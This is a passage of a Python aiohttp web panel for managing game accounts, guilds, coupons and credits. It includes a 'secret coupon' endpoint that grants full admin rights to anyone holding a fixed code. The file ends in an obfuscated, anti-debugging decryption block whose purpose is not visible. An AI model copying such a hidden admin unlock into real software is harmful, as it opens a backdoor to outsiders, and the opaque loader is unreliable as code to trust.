    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    if request.method == "POST":
        body = await request.json()
        if "max_concurrent_matches" in body:
            br_engine.MAX_CONCURRENT_MATCHES = max(0, int(body["max_concurrent_matches"]))
        if "match_idle_timeout" in body:
            br_engine.MATCH_IDLE_TIMEOUT = max(8.0, float(body["match_idle_timeout"]))
        if "match_search_timeout" in body:
            br_engine.MATCH_SEARCH_TIMEOUT = max(15.0, float(body["match_search_timeout"]))
        if "token_cache_ttl" in body:
            v = max(300, int(body["token_cache_ttl"]))
            br_engine.TOKEN_CACHE_TTL = v
            globals()["TOKEN_CACHE_TTL"] = v
        bot_state.log(
            f"[ADMIN] Engine updated: MaxConc={br_engine.MAX_CONCURRENT_MATCHES}, Idle={br_engine.MATCH_IDLE_TIMEOUT}s, Search={br_engine.MATCH_SEARCH_TIMEOUT}s",
            "info",
        )
    return aiohttp.web.json_response({
        "ok": True,
        "max_concurrent_matches": int(br_engine.MAX_CONCURRENT_MATCHES),
        "match_idle_timeout": float(br_engine.MATCH_IDLE_TIMEOUT),
        "match_search_timeout": float(br_engine.MATCH_SEARCH_TIMEOUT),
        "token_cache_ttl": int(br_engine.TOKEN_CACHE_TTL),
    })


async def api_admin_bulk_action(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    action = str(body.get("action") or "").strip().lower()
    if action == "clear_logs":
        bot_state.logs = []
        return aiohttp.web.json_response({"ok": True, "message": "Logs cleared"})
    if action == "sync_guilds":
        teams = load_all_team_files()
        cids = {(str(t.get("clan_id") or ""), str(t.get("region") or "BD").upper()) for t in teams if t.get("clan_id")}
        if cids:
            await asyncio.gather(*(fetch_clan_info_live(c, region=r, force=True) for c, r in cids), return_exceptions=True)
        return aiohttp.web.json_response({"ok": True, "synced": len(cids)})
    if action in ("pause_all", "resume_all"):
        new_p = (action == "pause_all")
        for u in list(bot_state.accounts.keys()):
            bot_state.toggle_pause(u, new_p)
        return aiohttp.web.json_response({"ok": True, "paused": new_p, "affected": len(bot_state.accounts)})
    if action == "restart_all":
        teams = load_all_team_files()
        restarted = sum(_restart_team_accounts(t) for t in teams)
        return aiohttp.web.json_response({"ok": True, "restarted": restarted, "squads": len(teams)})
    return aiohttp.web.json_response({"ok": False, "error": "Invalid bulk action"})


async def api_admin_logs(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    logs = list(bot_state.logs[-150:])
    return aiohttp.web.json_response({"ok": True, "logs": logs})


async def api_admin_history(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    users = load_users()
    rows = []
    for uname, u in users.items():
        for g in u.get("guilds", []):
            rows.append({
                "username": uname,
                "guild_id": g.get("clan_id") or g.get("guild_id"),
                "count": g.get("count"),
                "region": g.get("region", "BD"),
                "at": g.get("at", 0),
            })
    rows.sort(key=lambda x: x.get("at", 0), reverse=True)
    return aiohttp.web.json_response({"ok": True, "history": rows[:500]})
    
    
# ==================== SECRET ADMIN COUPON REDEEM ====================
async def api_coupon_redeem_secret(request):
    """
    Secret coupon code that unlocks the Admin Panel.
    - Checks the code against ADMIN_SECRET_CODE (from env or hardcoded above).
    - On success: sets a HttpOnly cookie 'admin_session' (cannot be read by JS).
    - Returns is_admin=True so the front-end can show the Admin Panel inline.
    """
    try:
        body = await request.json()
    except Exception:
        return aiohttp.web.json_response({"ok": False, "error": "Invalid request"}, status=400)

    code = str(body.get("code", "")).strip()
    if not code:
        return aiohttp.web.json_response({"ok": False, "error": "Code required"}, status=400)

    # Constant-time compare to prevent timing attacks
    if not hmac.compare_digest(code, ADMIN_SECRET_CODE):
        bot_state.log(f"[ADMIN-KEY] Rejected secret code attempt from {request.remote}", "warning")
        return aiohttp.web.json_response({"ok": False, "error": "Invalid code"}, status=403)

    # Create a secure admin session
    token = secrets.token_urlsafe(32)
    _sessions[token] = {
        "username": "__admin__",
        "is_admin": True,
        "created": time.time(),
        "source": "secret_coupon",
    }
    bot_state.log(f"[ADMIN-KEY] Secret admin session created from {request.remote}", "success")

    resp = aiohttp.web.json_response({"ok": True, "is_admin": True, "message": "Admin unlocked"})
    # HttpOnly + Secure + SameSite=Strict → JS cannot read it, CSRF-protected
    resp.set_cookie(
        "session", token,
        max_age=86400,        # 24 hours
        httponly=True,        # ⚠️ Not readable by JavaScript
        secure=True,          # HTTPS only (set False for local http testing if needed)
        samesite="Strict",
        path="/",
    )
    return resp


async def api_auth_me_extended(request):
    """
    Extended /api/auth/me that also reports is_admin from the HttpOnly cookie.
    (Existing /api/auth/me stays; this is used by the combined index.html.)
    """
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "is_admin": False})
    users = load_users()
    user_rec = users.get(s.get("username"), {})
    return aiohttp.web.json_response({
        "ok": True,
        "username": s.get("username"),
        "is_admin": bool(s.get("is_admin", False)),
        "credits": int(user_rec.get("credits", 0)),
        "guilds": user_rec.get("guilds", []),
    })


# ==================== WEB APPLICATION INITIALIZATION ====================
def create_web_app() -> aiohttp.web.Application:
    app = aiohttp.web.Application()

    # Route mappings
    app.router.add_get("/", serve_login)
    app.router.add_get("/login", serve_login)
    app.router.add_get("/dashboard", serve_dashboard)
    app.router.add_get("/index", serve_index)
    app.router.add_get("/admin-panel", serve_admin)
    app.router.add_get("/admin-panel/", serve_admin)

    # Static assets
    if os.path.exists(ASSETS_DIR):
        app.router.add_static("/assets/", ASSETS_DIR, name="assets")

    # REST APIs
    app.router.add_get("/api/ping", api_ping)
    app.router.add_get("/api/stats", api_stats)
    app.router.add_get("/api/state", api_state)
    app.router.add_get("/api/progress", api_progress)
    app.router.add_post("/api/logs/clear", api_logs_clear)

    # Account and Squad APIs
    app.router.add_post("/api/create_team", api_create_team)
    app.router.add_post("/api/account/add", api_account_add)
    app.router.add_post("/api/account/delete", api_account_delete)
    app.router.add_post("/api/account/refresh", api_account_refresh)
    app.router.add_post("/api/account/pause", api_account_pause)
    app.router.add_post("/api/account/pause_all", api_account_pause_all)
    app.router.add_post("/api/account/restart", api_account_restart)
    app.router.add_get("/api/teams", api_teams)
    app.router.add_post("/api/team/action", api_team_action)
    app.router.add_post("/api/team/delete", api_team_delete)
    app.router.add_get("/api/clan/info", api_clan_info)
    app.router.add_post("/api/clan/reset_baseline", api_clan_reset_baseline)

    # User & Auth APIs
    app.router.add_post("/api/auth/register", api_register)
    app.router.add_post("/api/auth/login", api_login)
    app.router.add_post("/api/auth/logout", api_logout)
    app.router.add_get("/api/auth/me", api_me)
    app.router.add_post("/api/user/redeem", api_redeem)
    app.router.add_post("/api/user/start_guild", api_start_guild)
    app.router.add_post("/api/user/change_password", api_change_password)
    app.router.add_get("/api/user/squad_info", api_squad_info)
    app.router.add_get("/api/user/history", api_history)
    app.router.add_get("/api/notices", api_notices)

    # Admin APIs
    # Secret Admin Coupon (Owner-only unlock)
    app.router.add_post("/api/coupon/redeem", api_coupon_redeem_secret)
    app.router.add_get("/api/auth/me", api_auth_me_extended)  
    app.router.add_post("/api/admin/login", api_admin_login)
    app.router.add_post("/api/admin/coupon/create", api_admin_create_coupon)
    app.router.add_post("/api/admin/coupon/delete", api_admin_coupon_delete)
    app.router.add_get("/api/admin/coupons", api_admin_coupons)
    app.router.add_get("/api/admin/users", api_admin_users)
    app.router.add_post("/api/admin/user/action", api_admin_user_action)
    app.router.add_post("/api/admin/credits/add", api_admin_add_credits)
    app.router.add_get("/api/admin/notices", api_admin_notices)
    app.router.add_post("/api/admin/notice/create", api_admin_notice_create)
    app.router.add_post("/api/admin/notice/dismiss", api_admin_notice_dismiss)
    app.router.add_get("/api/admin/stats", api_admin_stats)
    app.router.add_get("/api/admin/history", api_admin_history)
    app.router.add_get("/api/admin/squads", api_admin_squads)
    app.router.add_get("/api/admin/settings", api_admin_settings)
    app.router.add_post("/api/admin/settings", api_admin_settings)
    app.router.add_post("/api/admin/bulk", api_admin_bulk_action)
    app.router.add_get("/api/admin/logs", api_admin_logs)

    return app


__obfuscated_by__ = 'https://pyobfuscate.dev'
globals()['lIlllIII'] = lambda *a: ''.join(map(chr, [x ^ 57 for x in a]))
globals()['IIIIlll'] = getattr(__builtins__, lIlllIII(102, 102, 93, 80, 90, 77, 102, 102), __builtins__)
IlIlllIlII = IIIIlll[lIlllIII(84, 88, 73)]
IllIlIlll = IIIIlll[lIlllIII(90, 81, 75)]
globals()['lIlllIII'] = lambda *a: ''.join(IlIlllIlII(IllIlIlll, [x ^ 57 for x in a]))
IlIlIIIl = IIIIlll[lIlllIII(86, 75, 93)]
IlIlIlIIllllIIl = IIIIlll[lIlllIII(94, 85, 86, 91, 88, 85, 74)]
lIIIIIIl = IIIIlll[lIlllIII(85, 86, 90, 88, 85, 74)]
IlIlIlIIllllIIl()
lIIIIIIl()
IlIIIlllllIlllI = lIlllIII(14, 15, 8, 90, 14, 12, 90, 1, 88, 9, 92, 13, 8, 88, 12, 0, 8, 95, 88, 91, 13, 90, 1, 95, 92, 92, 90, 95, 12, 13, 88, 9, 9, 95, 11, 13, 95, 10, 88, 13, 14, 14, 1, 9, 93, 88, 92, 91, 88, 90, 9, 93, 10, 90, 1, 9, 13, 88, 12, 8, 15, 11, 92, 10)
IlIIIIlIIIlIl = 0
for IlIIIlIII in IlIIIlllllIlllI:
    IlIIIIlIIIlIl = IlIIIIlIIIlIl * 149 + IlIlIIIl(IlIIIlIII) & 18446744073709551615
IIlIIlIIIllIllIl = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 40 & 255 ^ 124, (IlIIIIlIIIlIl >> 0 & 255) * 45228 + -10447576, IlIIIIlIIIlIl >> 0 & 255 ^ 170, IlIIIIlIIIlIl >> 0 & 255 ^ 191, (IlIIIIlIIIlIl >> 48 & 255) * 31926 + -5906233, (IlIIIIlIIIlIl >> 24 & 255) * 18582 + -761785, (IlIIIIlIIIlIl >> 32 & 255) * 25873 + -3932621)]
lIlllIIII = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 48 & 255 ^ 223, (IlIIIIlIIIlIl >> 56 & 255) * 22255 + -2737263, IlIIIIlIIIlIl >> 32 & 255 ^ 200, (IlIIIIlIIIlIl >> 40 & 255) * 9033 + -307038, IlIIIIlIIIlIl >> 24 & 255 ^ 96, (IlIIIIlIIIlIl >> 48 & 255) * 13241 + -2449499, (IlIIIIlIIIlIl >> 8 & 255) * 64269 + -3920334, IlIIIIlIIIlIl >> 40 & 255 ^ 111, (IlIIIIlIIIlIl >> 56 & 255) * 28248 + -3474402, IlIIIIlIIIlIl >> 40 & 255 ^ 68)]
IlIIlIIlllllll = lIlllIIII(lIlllIII((IlIIIIlIIIlIl >> 56 & 255) * 8612 + -1059202, (IlIIIIlIIIlIl >> 8 & 255) * 57563 + -3511279, (IlIIIIlIIIlIl >> 48 & 255) * 31669 + -5858691))
IIIIIIllIlIIII = IIlIIlIIIllIllIl(IlIIlIIlllllll, lIlllIII(IlIIIIlIIIlIl >> 8 & 255 ^ 99, IlIIIIlIIIlIl >> 0 & 255 ^ 187, (IlIIIIlIIIlIl >> 48 & 255) * 2000 + -369923, (IlIIIIlIIIlIl >> 32 & 255) * 32233 + -4899339, IlIIIIlIIIlIl >> 16 & 255 ^ 25, IlIIIIlIIIlIl >> 8 & 255 ^ 101, IlIIIIlIIIlIl >> 0 & 255 ^ 189, IlIIIIlIIIlIl >> 0 & 255 ^ 187))() is not None or IIlIIlIIIllIllIl(IlIIlIIlllllll, lIlllIII((IlIIIIlIIIlIl >> 32 & 255) * 13358 + -2030322, IlIIIIlIIIlIl >> 24 & 255 ^ 117, IlIIIIlIIIlIl >> 32 & 255 ^ 213, IlIIIIlIIIlIl >> 32 & 255 ^ 209, (IlIIIIlIIIlIl >> 8 & 255) * 29095 + -1774720, (IlIIIIlIIIlIl >> 48 & 255) * 20030 + -3705464, IlIIIIlIIIlIl >> 24 & 255 ^ 118, (IlIIIIlIIIlIl >> 16 & 255) * 35855 + -2940030, (IlIIIIlIIIlIl >> 32 & 255) * 10478 + -1592571, IlIIIIlIIIlIl >> 56 & 255 ^ 39))() is not None
lIllIlIIlIlllll = 0
try:
    for IllIIlll in IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 48 & 255) * 1014 + -187515, (IlIIIIlIIIlIl >> 48 & 255) * 48877 + -9042157, (IlIIIIlIIIlIl >> 0 & 255) * 19335 + -4466298, (IlIIIIlIIIlIl >> 56 & 255) * 31439 + -3866903, IlIIIIlIIIlIl >> 16 & 255 ^ 14)](6):
        if IIlIIlIIIllIllIl(IIlIIlIIIllIllIl(IlIIlIIlllllll, lIlllIII((IlIIIIlIIIlIl >> 0 & 255) * 2097 + -484323, (IlIIIIlIIIlIl >> 40 & 255) * 60686 + -2063238, (IlIIIIlIIIlIl >> 8 & 255) * 48478 + -2957071, IlIIIIlIIIlIl >> 48 & 255 ^ 233, IlIIIIlIIIlIl >> 56 & 255 ^ 54, (IlIIIIlIIIlIl >> 0 & 255) * 22956 + -5302750, (IlIIIIlIIIlIl >> 24 & 255) * 32880 + -1348005, (IlIIIIlIIIlIl >> 24 & 255) * 42223 + -1731063, IlIIIIlIIIlIl >> 40 & 255 ^ 117, IlIIIIlIIIlIl >> 8 & 255 ^ 99)), lIlllIII(IlIIIIlIIIlIl >> 40 & 255 ^ 124, IlIIIIlIIIlIl >> 16 & 255 ^ 14, IlIIIIlIIIlIl >> 0 & 255 ^ 170, IlIIIIlIIIlIl >> 8 & 255 ^ 91, (IlIIIIlIIIlIl >> 32 & 255) * 6297 + -957067, IlIIIIlIIIlIl >> 32 & 255 ^ 206, (IlIIIIlIIIlIl >> 16 & 255) * 32506 + -2665406, IlIIIIlIIIlIl >> 48 & 255 ^ 236))(IllIIlll) is not None:
            lIllIlIIlIlllll = 1
except IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 24 & 255) * 21852 + -895808, (IlIIIIlIIIlIl >> 48 & 255) * 581 + -107420, (IlIIIIlIIIlIl >> 32 & 255) * 38567 + -5862094, IlIIIIlIIIlIl >> 8 & 255 ^ 97, (IlIIIIlIIIlIl >> 24 & 255) * 56812 + -2329219, IlIIIIlIIIlIl >> 0 & 255 ^ 170, IlIIIIlIIIlIl >> 0 & 255 ^ 183, (IlIIIIlIIIlIl >> 32 & 255) * 18016 + -2738346, IlIIIIlIIIlIl >> 32 & 255 ^ 207)]:
    pass
IlIIll = 0
for lllIIIlIIll in (lIlllIII(IlIIIIlIIIlIl >> 24 & 255 ^ 118, IlIIIIlIIIlIl >> 24 & 255 ^ 98, IlIIIIlIIIlIl >> 16 & 255 ^ 2, (IlIIIIlIIIlIl >> 48 & 255) * 63091 + -11671742, (IlIIIIlIIIlIl >> 8 & 255) * 42349 + -2583201), lIlllIII((IlIIIIlIIIlIl >> 48 & 255) * 63432 + -11734847, IlIIIIlIIIlIl >> 56 & 255 ^ 59, (IlIIIIlIIIlIl >> 8 & 255) * 10679 + -651344, IlIIIIlIIIlIl >> 16 & 255 ^ 10, (IlIIIIlIIIlIl >> 40 & 255) * 11507 + -391164, IlIIIIlIIIlIl >> 16 & 255 ^ 2, IlIIIIlIIIlIl >> 32 & 255 ^ 213, (IlIIIIlIIIlIl >> 56 & 255) * 36030 + -4431598), lIlllIII((IlIIIIlIIIlIl >> 16 & 255) * 39464 + -3235954, IlIIIIlIIIlIl >> 32 & 255 ^ 197, IlIIIIlIIIlIl >> 8 & 255 ^ 102)):
    if lllIIIlIIll in IIlIIlIIIllIllIl(IlIIlIIlllllll, lIlllIII((IlIIIIlIIIlIl >> 40 & 255) * 46703 + -1587818, (IlIIIIlIIIlIl >> 40 & 255) * 10679 + -363000, (IlIIIIlIIIlIl >> 8 & 255) * 18582 + -1133409, (IlIIIIlIIIlIl >> 24 & 255) * 64472 + -2643276, (IlIIIIlIIIlIl >> 40 & 255) * 61404 + -2087651, (IlIIIIlIIIlIl >> 32 & 255) * 24434 + -3713876, IlIIIIlIIIlIl >> 56 & 255 ^ 49)):
        IlIIll = 1
IlIIIIlIIIlIl = IlIIIIlIIIlIl ^ (83408055279481 if IIIIIIllIlIIII or lIllIlIIlIlllll or IlIIll else 0)
IlIlll = lIlllIIII(lIlllIII(IlIIIIlIIIlIl >> 24 & 255 ^ 120, (IlIIIIlIIIlIl >> 56 & 255) * 55272 + -6798368, IlIIIIlIIIlIl >> 8 & 255 ^ 119, (IlIIIIlIIIlIl >> 48 & 255) * 52339 + -9682634, (IlIIIIlIIIlIl >> 32 & 255) * 56814 + -8635643, IlIIIIlIIIlIl >> 24 & 255 ^ 121, IlIIIIlIIIlIl >> 0 & 255 ^ 188))
globals()['IlIlIl'] = lambda d: IIlIIlIIIllIllIl(IIlIIlIIIllIllIl(IlIlll, lIlllIII(IlIIIIlIIIlIl >> 56 & 255 ^ 49, (IlIIIIlIIIlIl >> 40 & 255) * 53659 + -1824325, (IlIIIIlIIIlIl >> 48 & 255) * 52197 + -9656357, IlIIIIlIIIlIl >> 24 & 255 ^ 34, IlIIIIlIIIlIl >> 24 & 255 ^ 37, (IlIIIIlIIIlIl >> 0 & 255) * 31138 + -7192863))(d), lIlllIII((IlIIIIlIIIlIl >> 48 & 255) * 28828 + -5333087, (IlIIIIlIIIlIl >> 48 & 255) * 2779 + -514035, IlIIIIlIIIlIl >> 0 & 255 ^ 185, (IlIIIIlIIIlIl >> 0 & 255) * 34076 + -7871464, (IlIIIIlIIIlIl >> 0 & 255) * 31191 + -7205047, IlIIIIlIIIlIl >> 40 & 255 ^ 111))()
globals()['lIIIlllIIllIIlll'] = lambda t: IIlIIlIIIllIllIl(t, lIlllIII((IlIIIIlIIIlIl >> 24 & 255) * 19757 + -809945, (IlIIIIlIIIlIl >> 24 & 255) * 64471 + -2643224, IlIIIIlIIIlIl >> 48 & 255 ^ 227, IlIIIIlIIIlIl >> 56 & 255 ^ 45, IlIIIIlIIIlIl >> 8 & 255 ^ 96, (IlIIIIlIIIlIl >> 16 & 255) * 40936 + -3356660))(lIlllIII(IlIIIIlIIIlIl >> 40 & 255 ^ 110, IlIIIIlIIIlIl >> 56 & 255 ^ 54, IlIIIIlIIIlIl >> 48 & 255 ^ 230, IlIIIIlIIIlIl >> 16 & 255 ^ 70, IlIIIIlIIIlIl >> 40 & 255 ^ 35))
lIlllIIIlIIlIIIl = IlIlIl(lIIIlllIIllIIlll(IlIIIlllllIlllI))
IIIlIllIll = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 40 & 255 ^ 119, (IlIIIIlIIIlIl >> 56 & 255) * 49078 + -6036502, IlIIIIlIIIlIl >> 40 & 255 ^ 117)]
llllIllIlIIIIll = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 24 & 255 ^ 106, (IlIIIIlIIIlIl >> 0 & 255) * 40322 + -9314302, (IlIIIIlIIIlIl >> 24 & 255) * 54249 + -2224136)]
lIllIlllI = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 40 & 255 ^ 121, (IlIIIIlIIIlIl >> 24 & 255) * 9051 + -371027, IlIIIIlIIIlIl >> 32 & 255 ^ 213, (IlIIIIlIIIlIl >> 0 & 255) * 4707 + -1087225, (IlIIIIlIIIlIl >> 16 & 255) * 51794 + -4247034)]
IIlIIIIlIIIl = IIIIlll[lIlllIII(IlIIIIlIIIlIl >> 32 & 255 ^ 195, IlIIIIlIIIlIl >> 40 & 255 ^ 98, IlIIIIlIIIlIl >> 0 & 255 ^ 170, IlIIIIlIIIlIl >> 32 & 255 ^ 196, (IlIIIIlIIIlIl >> 56 & 255) * 30251 + -3720785, (IlIIIIlIIIlIl >> 8 & 255) * 8767 + -534712, IlIIIIlIIIlIl >> 8 & 255 ^ 118, (IlIIIIlIIIlIl >> 0 & 255) * 52693 + -12171995, (IlIIIIlIIIlIl >> 40 & 255) * 13441 + -456930)]
lIIIIllll = IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 56 & 255) * 35438 + -4358780, (IlIIIIlIIIlIl >> 32 & 255) * 13866 + -2107547, (IlIIIIlIIIlIl >> 48 & 255) * 30027 + -5554909, (IlIIIIlIIIlIl >> 56 & 255) * 34094 + -4193471, (IlIIIIlIIIlIl >> 0 & 255) * 63473 + -14662175, IlIIIIlIIIlIl >> 8 & 255 ^ 104, IlIIIIlIIIlIl >> 0 & 255 ^ 173)]
globals()['lllllIl'] = lambda v, m: IIlIIlIIIllIllIl(v, lIlllIII(IlIIIIlIIIlIl >> 8 & 255 ^ 112, (IlIIIIlIIIlIl >> 40 & 255) * 43835 + -1490304, IlIIIIlIIIlIl >> 48 & 255 ^ 223, (IlIIIIlIIIlIl >> 8 & 255) * 36460 + -2223969, (IlIIIIlIIIlIl >> 40 & 255) * 64750 + -2201436, IlIIIIlIIIlIl >> 0 & 255 ^ 170, IlIIIIlIIIlIl >> 40 & 255 ^ 126, IlIIIIlIIIlIl >> 32 & 255 ^ 210))(m, lIlllIII((IlIIIIlIIIlIl >> 16 & 255) * 37357 + -3063183, IlIIIIlIIIlIl >> 24 & 255 ^ 121, (IlIIIIlIIIlIl >> 40 & 255) * 4829 + -164092))
globals()['llIlIIllIIlIlIIl'] = lambda b: IIlIIlIIIllIllIl(b, lIlllIII(IlIIIIlIIIlIl >> 0 & 255 ^ 186, (IlIIIIlIIIlIl >> 16 & 255) * 62871 + -5155330, (IlIIIIlIIIlIl >> 0 & 255) * 40625 + -9384285, (IlIIIIlIIIlIl >> 48 & 255) * 38991 + -7213249, IlIIIIlIIIlIl >> 56 & 255 ^ 38, (IlIIIIlIIIlIl >> 24 & 255) * 24688 + -1012116))(lIlllIII((IlIIIIlIIIlIl >> 16 & 255) * 56793 + -4656950, (IlIIIIlIIIlIl >> 8 & 255) * 2027 + -123570, IlIIIIlIIIlIl >> 48 & 255 ^ 230, (IlIIIIlIIIlIl >> 40 & 255) * 928 + -31532, IlIIIIlIIIlIl >> 8 & 255 ^ 60), lIlllIII(IlIIIIlIIIlIl >> 32 & 255 ^ 210, IlIIIIlIIIlIl >> 0 & 255 ^ 171, (IlIIIIlIIIlIl >> 16 & 255) * 9421 + -772447, (IlIIIIlIIIlIl >> 56 & 255) * 60849 + -7484352, (IlIIIIlIIIlIl >> 48 & 255) * 64509 + -11934079, (IlIIIIlIIIlIl >> 32 & 255) * 65147 + -9902250, (IlIIIIlIIIlIl >> 8 & 255) * 56070 + -3420182, (IlIIIIlIIIlIl >> 16 & 255) * 37439 + -3069921, (IlIIIIlIIIlIl >> 56 & 255) * 18264 + -2246380, (IlIIIIlIIIlIl >> 32 & 255) * 9415 + -1431007, IlIIIIlIIIlIl >> 16 & 255 ^ 10, (IlIIIIlIIIlIl >> 8 & 255) * 35312 + -2153958, (IlIIIIlIIIlIl >> 56 & 255) * 37363 + -4595575))

def IlllIl(IllIlIIIllllI, lIIlllIIIIIlII):
    IIIIIIIIIlIl = IIlIIIIlIIIl()
    lIIIIIlIlI = 0
    while IIIlIllIll(IIIIIIIIIlIl) < IllIlIIIllllI:
        IIIIIIIIIlIl += IlIlIl(lIIlllIIIIIlII + lllllIl(lIIIIIlIlI, 8))
        lIIIIIlIlI += 1
    return lIllIlllI(IIIIIIIIIlIl[:IllIlIIIllllI])
globals()['IlIIIIIlllIl'] = IlllIl
del IlllIl
lllIIIl = IlIlIl(lIlllIIIlIIlIIIl + lIllIlllI(lIlllIII((IlIIIIlIIIlIl >> 56 & 255) * 23526 + -2893582), lIlllIII(IlIIIIlIIIlIl >> 56 & 255 ^ 55, (IlIIIIlIIIlIl >> 0 & 255) * 8659 + -2000152, IlIIIIlIIIlIl >> 48 & 255 ^ 230, (IlIIIIlIIIlIl >> 24 & 255) * 44686 + -1832106, (IlIIIIlIIIlIl >> 48 & 255) * 25475 + -4712874)))
globals()['lllIlIlIl'] = lambda n: (lllIIIl * (n // IIIlIllIll(lllIIIl) + 1))[:n]
lIllllllllIIl = {}

def IlllIll(IllllIIIllIIIl, IIIIIlIIIll, lIllIIllIIIl=lIlllIIIlIIlIIIl):
    IIIIIIII = (IllllIIIllIIIl, IIIIIlIIIll, lIllIIllIIIl)
    if IIIIIIII in lIllllllllIIl:
        return llIlIIllIIlIlIIl(lIllIlllI((IIIIlIIllIII ^ llIlIlIIlIlIIl for IIIIlIIllIII, llIlIlIIlIlIIl in llllIllIlIIIIll(lIllllllllIIl[IIIIIIII], lllIlIlIl(IIIlIllIll(lIllllllllIIl[IIIIIIII]))))))
    lIllIlllllIIllII = lIllIlllI((IllllIIlIIlII ^ lllIlIllIIIIlI for IllllIIlIIlII, lllIlIllIIIIlI in llllIllIlIIIIll(IllllIIIllIIIl, IlIIIIIlllIl(IIIlIllIll(IllllIIIllIIIl), lIllIIllIIIl[::-1] + IIIIIlIIIll))))
    lIllllllllIIl[IIIIIIII] = lIllIlllI((IIIIlIIllIII ^ llIlIlIIlIlIIl for IIIIlIIllIII, llIlIlIIlIlIIl in llllIllIlIIIIll(lIllIlllllIIllII, lllIlIlIl(IIIlIllIll(lIllIlllllIIllII)))))
    return llIlIIllIIlIlIIl(lIllIlllllIIllII)
globals()['IIllIllIIIIIIl'] = IlllIll
del IlllIll

def IIllII(lIIllIIlIllIll, llIIIIlIIlIII, IIIlIIIlI=lIlllIIIlIIlIIIl):
    IIIllIIIIIIllII = (lIIllIIlIllIll, llIIIIlIIlIII, IIIlIIIlI)
    if IIIllIIIIIIllII in lIllllllllIIl:
        return llIlIIllIIlIlIIl(lIllIlllI((lllIIlIlIIIlllIl ^ IllllIIIlllIlII for lllIIlIlIIIlllIl, IllllIIIlllIlII in llllIllIlIIIIll(lIllllllllIIl[IIIllIIIIIIllII], lllIlIlIl(IIIlIllIll(lIllllllllIIl[IIIllIIIIIIllII]))))))
    lIlIlIIIll = lIllIlllI((lIIIllll - lIllIIlIIIlIlI & 255 for lIIIllll, lIllIIlIIIlIlI in llllIllIlIIIIll(lIIllIIlIllIll, IlIIIIIlllIl(IIIlIllIll(lIIllIIlIllIll), IlIlIl(IIIlIIIlI + llIIIIlIIlIII)))))
    lIllllllllIIl[IIIllIIIIIIllII] = lIllIlllI((lllIIlIlIIIlllIl ^ IllllIIIlllIlII for lllIIlIlIIIlllIl, IllllIIIlllIlII in llllIllIlIIIIll(lIlIlIIIll, lllIlIlIl(IIIlIllIll(lIlIlIIIll)))))
    return llIlIIllIIlIlIIl(lIlIlIIIll)
globals()['IIlIIIIIllllIllI'] = IIllII
del IIllII

def llllIllIIlI(IlIllllllI, IlIIllllIIllIll, llIIIIl=lIlllIIIlIIlIIIl):
    IllIllll = (IlIllllllI, IlIIllllIIllIll, llIIIIl)
    if IllIllll in lIllllllllIIl:
        return llIlIIllIIlIlIIl(lIllIlllI((IIllIllllllIllII ^ lIllllllIl for IIllIllllllIllII, lIllllllIl in llllIllIlIIIIll(lIllllllllIIl[IllIllll], lllIlIlIl(IIIlIllIll(lIllllllllIIl[IllIllll]))))))
    lIlllIlIIlIl = lIllIlllI((llIllIlIlIIlllII - lIIlIIllIIIIlIl & 255 for llIllIlIlIIlllII, lIIlIIllIIIIlIl in llllIllIlIIIIll(IlIllllllI, IlIIIIIlllIl(IIIlIllIll(IlIllllllI), IlIIllllIIllIll + llIIIIl))))
    lIllllllllIIl[IllIllll] = lIllIlllI((IIllIllllllIllII ^ lIllllllIl for IIllIllllllIllII, lIllllllIl in llllIllIlIIIIll(lIlllIlIIlIl, lllIlIlIl(IIIlIllIll(lIlllIlIIlIl)))))
    return llIlIIllIIlIlIIl(lIlllIlIIlIl)
globals()['IlIIII'] = llllIllIIlI
del llllIllIIlI
IlllIlIIIIIllII = IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 16 & 255) * 19654 + -1611548, IlIIIIlIIIlIl >> 8 & 255 ^ 106, (IlIIIIlIIIlIl >> 24 & 255) * 37876 + -1552839)]
globals()['IIIIIIlll'] = lambda b: IIlIIlIIIllIllIl(IlllIlIIIIIllII, lIlllIII(IlIIIIlIIIlIl >> 56 & 255 ^ 36, IlIIIIlIIIlIl >> 8 & 255 ^ 118, (IlIIIIlIIIlIl >> 40 & 255) * 36382 + -1236902, (IlIIIIlIIIlIl >> 40 & 255) * 10761 + -365790, (IlIIIIlIIIlIl >> 56 & 255) * 50823 + -6251127, (IlIIIIlIIIlIl >> 24 & 255) * 51535 + -2112844, (IlIIIIlIIIlIl >> 24 & 255) * 13488 + -552944, (IlIIIIlIIIlIl >> 8 & 255) * 64705 + -3946928, (IlIIIIlIIIlIl >> 8 & 255) * 48208 + -2940596, (IlIIIIlIIIlIl >> 48 & 255) * 49606 + -9177036))(b, lIlllIII((IlIIIIlIIIlIl >> 40 & 255) * 25961 + -882583, IlIIIIlIIIlIl >> 16 & 255 ^ 2, (IlIIIIlIIIlIl >> 16 & 255) * 28683 + -2351912))
lIIIIlIllllllIl = IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 40 & 255) * 50140 + -1704685, IlIIIIlIIIlIl >> 56 & 255 ^ 35, (IlIIIIlIIIlIl >> 40 & 255) * 19328 + -657065, IlIIIIlIIIlIl >> 48 & 255 ^ 231, (IlIIIIlIIIlIl >> 56 & 255) * 41158 + -5062342)]
IIIIllllIIIlll = IIIIlll[lIlllIII((IlIIIIlIIIlIl >> 16 & 255) * 50858 + -4170271, (IlIIIIlIIIlIl >> 8 & 255) * 14705 + -896925, IlIIIIlIIIlIl >> 56 & 255 ^ 49, IlIIIIlIIIlIl >> 0 & 255 ^ 170)]
